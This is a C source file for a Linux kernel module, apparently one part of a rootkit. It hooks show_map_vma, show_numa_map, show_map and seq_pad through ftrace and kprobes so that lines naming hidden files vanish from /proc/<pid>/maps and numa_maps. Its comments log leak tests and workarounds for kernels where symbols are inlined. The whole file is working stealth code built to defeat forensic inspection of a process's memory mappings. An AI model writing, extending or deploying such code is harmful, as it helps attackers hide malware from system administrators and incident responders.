#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"
#include "../include/hiding_maps.h"

static void (*orig_show_map_vma)(struct seq_file *m, struct vm_area_struct *vma);

/* v8.12 pre-audit: /proc/<pid>/numa_maps prints the file path directly
 * (fs/proc/task_mmu.c show_numa_map -> seq_path) and never goes through
 * show_map_vma, so the maps hook left this reader leaking hidden paths
 * for any mmap'ed hidden file. Same skip-the-line pattern. */
static int (*orig_show_numa_map)(struct seq_file *m, void *v);

static notrace int hooked_show_numa_map(struct seq_file *m, void *v)
{
    struct vm_area_struct *vma = v;
    struct file *f;
    char *buf;

    if (likely(vma)) {
        f = vma->vm_file;
        if (f && f->f_path.dentry) {
            buf = __getname();
            if (buf) {
                char *p = d_path(&f->f_path, buf, PATH_MAX);
                if (!IS_ERR(p) && should_hide_path_kern(p)) {
                    __putname(buf);
                    return 0; /* skip this mapping line entirely */
                }
                __putname(buf);
            }
        }
    }
    return orig_show_numa_map(m, v);
}

static notrace void hooked_show_map_vma(struct seq_file *m, struct vm_area_struct *vma)
{
    struct file *f;
    char *buf;

    if (likely(vma)) {
        f = vma->vm_file;
        if (f && f->f_path.dentry) {
            buf = __getname();
            if (buf) {
                char *p = d_path(&f->f_path, buf, PATH_MAX);
                if (!IS_ERR(p) && should_hide_path_kern(p)) {
                    __putname(buf);
                    return; /* skip this mapping line entirely */
                }
                __putname(buf);
            }
            /* buffer alloc failure: fail-open (print) — availability first */
        }
    }
    orig_show_map_vma(m, vma);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("show_map_vma", hooked_show_map_vma, &orig_show_map_vma),
    HOOK("show_numa_map", hooked_show_numa_map, &orig_show_numa_map),
};
#else
/* P6 phase 5: show_map_vma on the kprobe backend (<4.17). C-ABI args:
 * (struct seq_file *m = di, struct vm_area_struct *vma = si). The
 * ftrace body needs a PATH_MAX d_path buffer (__getname sleeps), which
 * is illegal in INT3 context — so the kprobe twin reads the path into
 * a per-CPU 512-byte buffer (pattern decision needs prefix+basename
 * only, same reasoning as nch_stat_pcpu_buf in hiding_stat.c). d_path
 * only reads kernel memory (no pagefault_disable needed); the per-CPU
 * buffer exists purely to avoid the sleeping __getname allocator in
 * the preempt-off INT3 context. Decision via
 * should_hide_path_kern on the truncated path; truncation → fail-open
 * (print). Hide → NCH_HIDE_ZERO: the retq/ax=0 gadget stops the real
 * show_map_vma before it prints the line, exactly what the ftrace
 * tier's early return does. show_numa_map stays ftrace-only (P6
 * backlog, no battery coverage). */
#define NCH_MAPS_PATH_BUF 512
static DEFINE_PER_CPU(char[NCH_MAPS_PATH_BUF], nch_maps_pcpu_buf);

static int hook_show_map_vma_kp(struct pt_regs *regs)
{
    struct vm_area_struct *vma = (struct vm_area_struct *)regs->si;
    struct file *f;
    char *buf;
    char *p;
    /* One-shot liveness probe: C13d still leaks on 4.4 with the kprobe
     * registered and nothing skipped. Print once on the first mapped
     * file seen: 'maps kprobe alive (path ...)' proves the probe fires
     * and the filter decision missed; silence means the site never
     * fires (inlined/unused symbol) despite resolving. */
    static bool nch_maps_alive_printed;
    static DEFINE_SPINLOCK(nch_maps_alive_lock);

    if (!vma)
        return 0;
    f = vma->vm_file;
    if (!f || !f->f_path.dentry)
        return 0;

    buf = this_cpu_ptr(nch_maps_pcpu_buf);
    p = d_path(&f->f_path, buf, NCH_MAPS_PATH_BUF);
    if (IS_ERR(p))
        return 0;               /* fail-open: let the line print */
    if (!READ_ONCE(nch_maps_alive_printed)) {
        unsigned long flags;

        spin_lock_irqsave(&nch_maps_alive_lock, flags);
        if (!nch_maps_alive_printed) {
            nch_maps_alive_printed = true;
            pr_err("nch: maps kprobe alive (path %s)\n", p);
        }
        spin_unlock_irqrestore(&nch_maps_alive_lock, flags);
    }
    return should_hide_path_kern(p) ? NCH_HIDE_ZERO : 0;
}

/* Fallback site for kernels where show_map_vma is inlined into its
 * single remaining caller (Ubuntu 4.4: the kallsyms symbol resolves but
 * the kprobe never fires — matrix 7a0c2b2 cell 10 printed no 'maps
 * kprobe alive' line while C13d leaked). show_map is the seq .show
 * callback: its address is taken by seq_operations, so it cannot be
 * inlined; args are the same (m=di, vma=si). When BOTH sites fire the
 * show_map_vma suppress already stopped the line, so the second
 * decision is a harmless no-op. */
static int hook_show_map_kp(struct pt_regs *regs)
{
    struct vm_area_struct *vma = (struct vm_area_struct *)regs->si;
    struct file *f;
    char *buf;
    char *p;

    if (!vma)
        return 0;
    f = vma->vm_file;
    if (!f || !f->f_path.dentry)
        return 0;
    buf = this_cpu_ptr(nch_maps_pcpu_buf);
    p = d_path(&f->f_path, buf, NCH_MAPS_PATH_BUF);
    if (IS_ERR(p))
        return 0;               /* fail-open: let the line print */
    return should_hide_path_kern(p) ? NCH_HIDE_ZERO : 0;
}

/* Last-resort site for kernels where NEITHER show_map_vma nor show_map
 * resolves (Ubuntu 4.4: both kallsyms lookups returned -2 — matrix
 * 2533d64 cell 10 printed 'hook show_map_vma skipped (err -2)' AND
 * 'hook show_map skipped (err -2)' while C13d leaked). seq_pad is an
 * EXPORTED seq_file helper every seq .show calls at end-of-line; its
 * kprobe fires after the maps line is rendered, so the line is already
 * in the seq buffer. Filter: only act when the reader is a procfs
 * "maps" file; on a hidden-path match, rewind m->count to the start of
 * the offending line so seq_read never emits it. */
static int hook_seq_pad_kp(struct pt_regs *regs)
{
    struct seq_file *m = (struct seq_file *)regs->di;
    const char *name;
    int i, line_start;
    char *buf;

    if (!m || !m->file || !m->file->f_path.dentry)
        return 0;
    name = m->file->f_path.dentry->d_name.name;
    /* One-shot liveness probe: C13d still leaks on 4.4 with seq_pad
     * resolved and nothing skipped (matrix 50562095176). Print the
     * first seq_pad invocation's file name and buffer tail: if the
     * name is never "maps", the hook fires but the file check misses;
     * silence means seq_pad is inlined on 4.4 and never runs. */
    {
        static bool nch_seqpad_alive_printed;
        if (!READ_ONCE(nch_seqpad_alive_printed)) {
            WRITE_ONCE(nch_seqpad_alive_printed, true);
            pr_err("nch: seq_pad alive (name %s count %d tail %.60s)\n",
                   name ? name : "(null)",
                   m->count,
                   (m->buf && m->count > 0) ?
                           m->buf + max_t(int, 0, m->count - 60) : "");
        }
    }
    if (!name || strcmp(name, "maps") != 0)
        return 0;
    buf = m->buf;
    if (!buf || m->count <= 0 || m->size <= 0 || m->count > m->size)
        return 0;
    /* Walk the tail of the buffer for a hidden path fragment; the maps
     * line just written ends at m->count. Only the LAST line can be the
     * one show_map_vma just finished — earlier matches are older lines
     * the per-line sites (or this same filter) already handled. */
    {
        int end = m->count;
        int start = end - 1;
        int hit = -1;

        while (start >= 0 && buf[start] != '\n')
            start--;
        start++;                /* first char of the current line */
        for (i = start; i < end; i++) {
            if (buf[i] == '/' && i + 1 < end &&
                should_hide_path_kern(&buf[i]) &&
                i + 1 + strnlen(&buf[i + 1], end - i - 1) <= end) {
                hit = start;
                break;
            }
        }
        if (hit < 0)
            return 0;
        /* Truncate the line: rewind count to the previous newline (or
         * buffer start). The next .show overwrites from there. */
        line_start = hit > 0 ? hit - 1 : 0; /* include the prior '\n' */
        m->count = line_start;
    }
    return 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("show_map_vma", hook_show_map_vma_kp, NULL),
    HOOK("show_map", hook_show_map_kp, NULL),
    HOOK("seq_pad", hook_seq_pad_kp, NULL),
};
#endif

notrace int hiding_maps_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_maps_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
